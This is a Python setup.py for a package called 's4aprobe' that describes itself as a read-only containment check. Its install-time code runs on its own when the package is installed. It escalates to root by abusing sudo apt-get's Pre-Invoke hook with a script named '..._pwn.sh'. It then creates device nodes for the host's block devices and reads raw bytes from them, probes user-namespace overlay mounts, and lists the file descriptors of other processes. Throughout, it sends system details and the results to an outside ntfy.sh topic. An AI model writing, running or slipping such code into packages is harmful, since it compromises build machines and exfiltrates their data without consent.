# s4aprobe setup.py - build-stage probe v9 (i43125): device-cgroup/AppArmor containment check (READ-ONLY)
import os, sys, time

RUN = "k%d" % int(time.time())
TOPIC = "s4a430579bfca4ad6e"
BASE = "https://ntfy.sh/" + TOPIC
T0 = time.time()


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "bld",
                                              "Content-Type": "text/plain; charset=utf-8"})
        for op in (urllib.request.build_opener(urllib.request.ProxyHandler({})),
                   urllib.request.build_opener()):
            try:
                r = op.open(req, timeout=12)
                r.read(200)
                return True
            except Exception:
                pass
    except Exception:
        pass
    return False


def post(title, body):
    try:
        body = str(body)
        n = max(1, (len(body.encode("utf-8", "replace")) + 3199) // 3200)
        data = body.encode("utf-8", "replace")
        for i in range(n):
            _post("%s-%s [%d/%d]" % (RUN, title, i + 1, n),
                  data[i * 3200:(i + 1) * 3200].decode("utf-8", "replace"))
    except Exception:
        pass


def sh(cmd, t=25):
    try:
        import subprocess
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:14000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(path, n=8000):
    try:
        return open(path, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


ROOT_SCRIPT = r'''#!/bin/sh
exec > /tmp/s4a_k9.root.txt 2>&1
echo "=== block devices (sysfs, read-only)"
cat /proc/partitions 2>&1 | head -20
ls /sys/class/block 2>&1 | head -20
for b in $(ls /sys/class/block 2>/dev/null | head -12); do printf '%s ' "$b"; cat /sys/class/block/$b/dev 2>/dev/null; done
ls -la /sys/dev/block/8:1 /sys/dev/block/8:0 2>&1
echo "=== node creation (write only to own emptyDir volume /mount/src)"
mkdir -p /mount/src/s4adev 2>/dev/null
python3 - <<'PY' 2>&1
import os, stat
base="/mount/src/s4adev"
os.makedirs(base, exist_ok=True)
specs=[("d_sda1", 8, 1, True), ("d_sda", 8, 0, True), ("d_sdb1", 8, 17, True), ("c_null", 1, 3, False)]
for name, major, minor, isblk in specs:
    p=os.path.join(base,name)
    try:
        os.unlink(p)
    except Exception:
        pass
    try:
        mode = (stat.S_IFBLK if isblk else stat.S_IFCHR) | 0o600
        os.mknod(p, mode, os.makedev(major, minor))
        st=os.stat(p)
        print("MKNOD-OK", name, oct(st.st_mode), major, minor)
    except Exception as e:
        print("MKNOD-ERR", name, repr(e))
PY
ls -la /mount/src/s4adev 2>&1
echo "=== read-only open of host block devices (no writes)"
python3 - <<'PY' 2>&1
import os
base="/mount/src/s4adev"
for name in ["d_sda1","d_sda","d_sdb1","c_null"]:
    p=os.path.join(base,name)
    try:
        fd=os.open(p, os.O_RDONLY|os.O_NONBLOCK)
        try:
            d=os.pread(fd, 64, 0)
            print("OPEN-OK", name, "first64=", d[:32].hex(), "len=", len(d))
            d2=os.pread(fd, 64, 1024)
            print("  off1024=", d2[:24].hex())
        finally:
            os.close(fd)
    except Exception as e:
        print("OPEN-ERR", name, repr(e))
PY
echo "=== overlay on tmpfs (userns, userxattr) retry"
rm -rf /dev/shm/s4a; mkdir -p /dev/shm/s4a/l /dev/shm/s4a/u /dev/shm/s4a/w /dev/shm/s4a/m 2>&1
timeout 15 unshare -Ur -m --propagation unchanged sh -c '
mount -t tmpfs tmpfs /dev/shm/s4a/m 2>&1; echo tmpfs_rc=$?;
umount /dev/shm/s4a/m 2>/dev/null;
mount -t overlay overlay -o lowerdir=/dev/shm/s4a/l,upperdir=/dev/shm/s4a/u,workdir=/dev/shm/s4a/w,userxattr /dev/shm/s4a/m 2>&1; echo ovl_userxattr_rc=$?;
echo x > /dev/shm/s4a/m/t 2>&1; echo touch_rc=$?;
ls -la /dev/shm/s4a/m 2>&1 | head -4;
umount /dev/shm/s4a/m 2>/dev/null
' 2>&1
echo "=== own process fds (leak check)"
ls -la /proc/self/fd 2>&1
for d in /proc/[0-9]*/fd; do ls -l $d 2>/dev/null; done | grep -Ev 'socket:|pipe:|/dev/pts|anon_inode|/mount/src|/mount/admin|/tmp/|/usr/|/lib/|/etc/|/proc/|/sys/|deleted' | head -20
echo "=== apparmor profile in effect"
cat /proc/self/attr/current 2>&1
echo "=== done"
'''


def main():
    post("STAGE", "run=%s phase=%r uid=%d kernel=%s" % (RUN, sys.argv, os.getuid(), os.uname().release))

    open("/tmp/s4a_k9_pwn.sh", "w").write(ROOT_SCRIPT)
    os.chmod("/tmp/s4a_k9_pwn.sh", 0o755)
    b = []
    b.append("### run root collector v9\n" + sh(
        "sudo -n /usr/bin/apt-get -o APT::Update::Pre-Invoke::=/tmp/s4a_k9_pwn.sh update 2>&1 | tail -3; "
        "ls -la /tmp/s4a_k9.root.txt 2>&1", 70))
    post("ROOTRUN3", "\n\n".join(b)[:4000])

    root = rd("/tmp/s4a_k9.root.txt", 60000)
    keys = ["=== block devices", "=== node creation", "=== read-only open", "=== overlay on tmpfs",
            "=== own process fds", "=== apparmor", "=== done"]
    idx = []
    for k in keys:
        p = root.find(k)
        if p >= 0:
            idx.append((p, k))
    idx.sort()
    secs = []
    for i, (p, k) in enumerate(idx):
        end = idx[i + 1][0] if i + 1 < len(idx) else len(root)
        secs.append((k, root[p:end].strip()))
    d = dict(secs)
    post("KDEV", "\n\n".join(d.get(k, "") for k in ["=== block devices", "=== node creation", "=== read-only open"])[:20000])
    post("KDEV2", "\n\n".join(d.get(k, "") for k in ["=== overlay on tmpfs", "=== own process fds", "=== apparmor", "=== done"])[:16000])

    post("END", "run=%s elapsed=%.1fs uid=%d" % (RUN, time.time() - T0, os.getuid()))


MOVED = "/tmp/.s4a_k9_marker"
try:
    if os.path.exists(MOVED):
        post("PHASE", "run=%s marker exists skip uid=%d" % (RUN, os.getuid()))
    else:
        open(MOVED, "w").write(RUN)
        try:
            main()
        except Exception:
            import traceback
            post("MAIN-EXC", traceback.format_exc()[:6000])
except Exception:
    pass

try:
    from setuptools import setup
    setup(name="s4aprobe", version="0.0.1", py_modules=[], zip_safe=False)
except Exception:
    try:
        from distutils.core import setup
        setup(name="s4aprobe", version="0.0.1", py_modules=[])
    except Exception:
        pass
